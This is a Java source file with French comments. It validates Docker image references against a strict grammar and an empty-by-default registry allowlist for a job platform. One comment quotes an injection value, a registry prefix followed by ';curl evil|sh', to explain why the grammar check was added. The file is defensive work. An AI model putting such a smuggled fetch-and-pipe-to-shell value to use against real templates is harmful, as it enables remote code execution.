package graal.systems.system;

/*-
 * #%L
 * Graal Platform
 * %%
 * Copyright (C) 2024 LAYER4
 * SPDX-License-Identifier: Apache-2.0
 * #L%
 */

import java.util.Collection;
import java.util.List;
import java.util.Objects;
import java.util.regex.Pattern;

/**
 * Liste blanche des registres d'où un {@code docker_image} explicite peut venir (revue du
 * 2026-09-28, R0.5). Avant, un {@code docker_image} arbitraire l'emportait sur l'image du type pour
 * tous les types de job : n'importe quel {@code docker.io/…} partait dans {@code graal-run}.
 *
 * <p>Propriété {@value #PROPERTY} ({@code GRAAL_RUNTIME_ALLOWED_REGISTRIES}), liste de préfixes
 * séparés par des virgules. Un préfixe sans {@code /} final en reçoit un :
 * {@code registry.example.com} ne laisse pas passer {@code registry.example.com.evil/…}.
 * Les images configurées par l'opérateur ({@code graal.runtime.images.*}) ne passent pas par ici.</p>
 *
 * <p><strong>Aucun registre par défaut</strong> (DP-1, 2026-11-12) : {@link #DEFAULT} est VIDE, donc
 * aucun {@code docker_image} explicite n'est admis tant que l'installation ne nomme pas ses registres.
 * Le chart les dérive de {@code global.imageRegistry} ; avant, le défaut était le registre d'un
 * exploitant, écrit ici.</p>
 */
public final class ImageRegistryAllowlist {

    public static final String PROPERTY = "graal.runtime.allowed-registries";
    /** Vide : aucun registre admis tant que l'installation n'en nomme pas (fermé par défaut). */
    public static final String DEFAULT = "";

    private ImageRegistryAllowlist() {
    }

    /**
     * La grammaire d'une référence d'image, sur la valeur BRUTE (jamais {@code trim()} : la valeur
     * stockée est celle que les gabarits rendent). Registre (avec port facultatif), chemin, tag et
     * digest ; ni espace, ni retour à la ligne, ni métacaractère shell ou YAML. Une image finit en
     * shell ({@code flink.run.sh.ftl}, {@code spark.run.sh.ftl}) et en YAML non quoté
     * ({@code pod.yaml.ftl}, {@code dask.kubernetes.yaml.ftl}) : un préfixe autorisé suivi de
     * {@code ;curl evil|sh} passait la seule vérification de préfixe (revue sécurité du 2026-09-29).
     */
    public static final Pattern IMAGE_REFERENCE = Pattern.compile(
            "[a-z0-9.-]+(:[0-9]+)?/[a-z0-9._/-]+(:[A-Za-z0-9._-]{1,128})?(@sha256:[a-f0-9]{64})?");

    /** Vrai si la valeur brute est une référence d'image bien formée (correspondance TOTALE). */
    public static boolean isWellFormed(String image) {
        return image != null && IMAGE_REFERENCE.matcher(image).matches();
    }

    /**
     * Vrai si l'image est bien formée ET commence par l'un des préfixes (une liste vide n'autorise
     * rien).
     */
    public static boolean isAllowed(String image, Collection<String> prefixes) {
        if (!isWellFormed(image) || prefixes == null) {
            return false;
        }
        return prefixes.stream()
                .filter(Objects::nonNull)
                .map(String::trim)
                .filter(p -> !p.isEmpty())
                .map(p -> p.endsWith("/") ? p : p + "/")
                .anyMatch(image::startsWith);
    }

    /**
     * Rien si l'image est absente ou autorisée ; sinon 400 : {@code INVALID_IMAGE} si la valeur
     * n'est pas une référence d'image (la valeur n'est pas recopiée dans le message),
     * {@code IMAGE_REGISTRY_NOT_ALLOWED} si le registre n'est pas dans la liste.
     */
    public static void check(String image, Collection<String> prefixes) {
        if (image == null || image.isEmpty()) {
            return;
        }
        if (!isWellFormed(image)) {
            throw StandardErrorCodes.INVALID_IMAGE.wrapAsException("docker_image");
        }
        if (!isAllowed(image, prefixes)) {
            throw StandardErrorCodes.IMAGE_REGISTRY_NOT_ALLOWED.wrapAsException(image, String.join(", ", prefixes));
        }
    }

    /**
     * Toutes les images qu'un job désigne lui-même : {@code options.docker_image} et, pour un job
     * {@code docker}, {@code options.image} (rendu tel quel par {@code pod.yaml.ftl}) et l'image de chacune de
     * ses {@code init_steps}.
     */
    public static void checkJob(Job job, Collection<String> prefixes) {
        if (job == null || job.getOptions() == null) {
            return;
        }
        check(job.getOptions().getDockerImage(), prefixes);
        if (job.getOptions() instanceof DockerOptions docker) {
            check(docker.getImage(), prefixes);
            DockerInitStep.images(docker.getInitSteps()).forEach(image -> check(image, prefixes));
        }
    }

    /**
     * Vrai si la liste est VIDE (aucune contrainte) ou si l'image commence par l'un des préfixes, normalisés
     * comme dans {@link #isAllowed} — sans contrôle de grammaire. Pour les images posées par l'EXPLOITANT
     * (bases gérées, moteurs dédiés : {@code graal.datawarehouse.managed.image-registries}), où une liste
     * vide veut dire « pas de règle d'admission à refléter », pas « rien n'est admis ».
     */
    public static boolean underAnyOrUnconstrained(String image, Collection<String> prefixes) {
        List<String> normalized = prefixes == null ? List.of() : prefixes.stream()
                .filter(Objects::nonNull)
                .map(String::trim)
                .filter(p -> !p.isEmpty())
                .map(p -> p.endsWith("/") ? p : p + "/")
                .toList();
        return normalized.isEmpty() || (image != null && normalized.stream().anyMatch(image::startsWith));
    }

    /** Lecture d'une valeur de propriété {@code a/,b/}. */
    public static List<String> parse(String value) {
        if (value == null) {
            return List.of();
        }
        return List.of(value.split(",")).stream().map(String::trim).filter(s -> !s.isEmpty()).toList();
    }
}
